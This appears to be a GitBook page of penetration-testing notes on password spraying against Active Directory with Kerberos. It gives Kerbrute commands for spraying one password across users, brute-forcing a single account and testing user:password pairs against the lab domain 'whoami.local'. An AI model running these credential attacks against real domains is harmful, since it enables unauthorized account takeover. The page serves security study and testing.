---
description: >-
  Active Directory security notes for Password Spraying with Kerberos, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps.
icon: ticket
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---

# Password Spraying with Kerberos

### Principle

**Password Spraying** consists of testing the same password on several users.

Unlike a classic brute force, we avoid testing many passwords on a single account, which reduces the risk of account locking.

### Password spray with Kerbrute

Example with a specific password:

{% code overflow="wrap" %}
```bash
kerbrute passwordspray -d whoami.local --dc dc01.whoami.local usernames.txt 'Password123'
```
{% endcode %}

This command tests the password `Password123` on all users listed in `usernames.txt`.

<figure><img src="../../.gitbook/assets/image (3282).png" alt=""><figcaption></figcaption></figure>

### Brute force on a specific user

If we want to test several passwords on a specific user:

{% code overflow="wrap" %}
```bash
kerbrute bruteuser -d whoami.local --dc dc01.whoami.local passwords.txt Administrador
```
{% endcode %}

Ici, `passwords.txt` contient une liste de mots de passe.

<figure><img src="../../.gitbook/assets/image (3283).png" alt=""><figcaption></figcaption></figure>

### Brute force with user/password pairs

We can also use a file containing couples in the format:

```
username:password
```

Example:

```
Administrator:password12345
Jordan:hello1453
user1:Password123
```

Order :

{% code overflow="wrap" %}
```bash
kerbrute bruteforce -d whoami.local --dc dc01.whoami.local user_pw_file.txt
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3284).png" alt=""><figcaption></figcaption></figure>
